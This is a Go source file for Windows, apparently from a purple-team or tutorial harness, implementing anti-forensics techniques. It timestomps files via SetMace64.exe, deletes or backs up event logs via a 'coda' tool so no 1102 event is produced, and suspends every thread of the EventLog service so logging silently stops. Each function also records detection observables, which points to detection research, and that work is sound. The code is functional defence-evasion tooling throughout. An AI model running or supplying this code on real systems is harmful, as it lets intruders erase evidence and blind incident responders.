//go:build windows

package antiforensics

import (
	"fmt"
	"os/exec"
	"strings"
	"sync"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/svc/mgr"
)

// runCommand is a seam for tests.
var runCommand = func(name string, args ...string) ([]byte, error) {
	return exec.Command(name, args...).CombinedOutput()
}

// SyncTimestampsSetMACE invokes SetMace64.exe to rewrite both $SI and $FN
// timestamps:
//
//	SetMace64.exe <targetPath> -z "<timestamp>" -x
func SyncTimestampsSetMACE(setMacePath, targetPath, timestamp string) Result {
	r := Result{Technique: "Timestamps", Mode: "SetMACE"}
	if setMacePath == "" || targetPath == "" || timestamp == "" {
		r.Detail = "setMacePath, targetPath and timestamp are required"
		return r
	}
	out, err := runCommand(setMacePath, targetPath, "-z", timestamp, "-x")
	if err != nil {
		r.Detail = fmt.Sprintf("SetMACE failed: %v (%s)", err, strings.TrimSpace(string(out)))
		return r
	}
	r.Applied = true
	r.Detail = strings.TrimSpace(string(out))
	if r.Detail == "" {
		r.Detail = "SetMACE completed: -z " + timestamp + " -x"
	}
	r.Observable = "MFT-only detection recall 0/5 for SetMACE; with USN Journal correlation 5/5"
	return r
}

// CodaBackup runs `coda -B`: large logs are deleted, small logs are backed up
// to /TEMP or /tmp.
func CodaBackup(codaPath string) Result {
	return runCoda(codaPath, "-B", "CodaBackup", "coda -B: logs backed up/deleted, no 1102 event")
}

// CodaRestore runs `coda -R`: backed-up logs are restored to their original
// locations.
func CodaRestore(codaPath string) Result {
	return runCoda(codaPath, "-R", "CodaRestore", "coda -R: logs restored to original locations")
}

func runCoda(codaPath, flag, technique, observable string) Result {
	r := Result{Technique: technique}
	if codaPath == "" {
		r.Detail = "codaPath is required"
		return r
	}
	out, err := runCommand(codaPath, flag)
	if err != nil {
		r.Detail = fmt.Sprintf("coda %s failed: %v (%s)", flag, err, strings.TrimSpace(string(out)))
		return r
	}
	r.Applied = true
	r.Detail = strings.TrimSpace(string(out))
	if r.Detail == "" {
		r.Detail = "coda " + flag + " completed"
	}
	r.Observable = observable
	return r
}

var (
	eventLogMu      sync.Mutex
	eventLogHandles []windows.Handle
)

// eventLogPID returns the PID of the process hosting the EventLog service.
func eventLogPID() (uint32, error) {
	m, err := mgr.Connect()
	if err != nil {
		return 0, fmt.Errorf("connect SCM: %w", err)
	}
	defer m.Disconnect()
	s, err := m.OpenService("EventLog")
	if err != nil {
		return 0, fmt.Errorf("open EventLog service: %w", err)
	}
	defer s.Close()
	st, err := s.Query()
	if err != nil {
		return 0, fmt.Errorf("query EventLog service: %w", err)
	}
	if st.ProcessId == 0 {
		return 0, fmt.Errorf("EventLog service has no process id")
	}
	return st.ProcessId, nil
}

// SuspendEventLogThreads suspends every thread of the EventLog service
// process. The service stays "running" and no 1102 / service-stop event is
// produced; log writes simply stop until ResumeEventLogThreads is called.
//
// This is the "deeper tier" from the tutorial and is intentionally not
// exercised by unit tests (it would freeze the host's event logging).
func SuspendEventLogThreads() Result {
	r := Result{Technique: "EventLogSuspend"}
	eventLogMu.Lock()
	defer eventLogMu.Unlock()
	if len(eventLogHandles) > 0 {
		r.Detail = "EventLog threads already suspended"
		return r
	}
	pid, err := eventLogPID()
	if err != nil {
		r.Detail = err.Error()
		return r
	}
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPTHREAD, 0)
	if err != nil {
		r.Detail = fmt.Sprintf("CreateToolhelp32Snapshot: %v", err)
		return r
	}
	defer windows.CloseHandle(snap)

	suspendProc := kernel32.NewProc("SuspendThread")
	var te windows.ThreadEntry32
	te.Size = uint32(unsafe.Sizeof(te))
	if err := windows.Thread32First(snap, &te); err != nil {
		r.Detail = fmt.Sprintf("Thread32First: %v", err)
		return r
	}
	for {
		if te.OwnerProcessID == pid {
			h, oerr := windows.OpenThread(windows.THREAD_SUSPEND_RESUME, false, te.ThreadID)
			if oerr == nil {
				ret, _, _ := suspendProc.Call(uintptr(h))
				if uint32(ret) != 0xFFFFFFFF {
					eventLogHandles = append(eventLogHandles, h)
				} else {
					windows.CloseHandle(h)
				}
			}
		}
		if err := windows.Thread32Next(snap, &te); err != nil {
			break
		}
	}
	if len(eventLogHandles) == 0 {
		r.Detail = fmt.Sprintf("no EventLog threads suspended (pid=%d)", pid)
		return r
	}
	r.Applied = true
	r.Detail = fmt.Sprintf("suspended %d EventLog threads (pid=%d)", len(eventLogHandles), pid)
	r.Observable = "bulk thread suspend is an EDR thread-behaviour signal; no 1102, no service-stop event"
	return r
}

// ResumeEventLogThreads resumes threads suspended by SuspendEventLogThreads.
func ResumeEventLogThreads() Result {
	r := Result{Technique: "EventLogResume"}
	eventLogMu.Lock()
	defer eventLogMu.Unlock()
	if len(eventLogHandles) == 0 {
		r.Detail = "no suspended EventLog threads"
		return r
	}
	resumeProc := kernel32.NewProc("ResumeThread")
	resumed := 0
	for _, h := range eventLogHandles {
		if ret, _, _ := resumeProc.Call(uintptr(h)); uint32(ret) != 0xFFFFFFFF {
			resumed++
		}
		windows.CloseHandle(h)
	}
	eventLogHandles = nil
	r.Applied = true
	r.Detail = fmt.Sprintf("resumed %d EventLog threads", resumed)
	return r
}
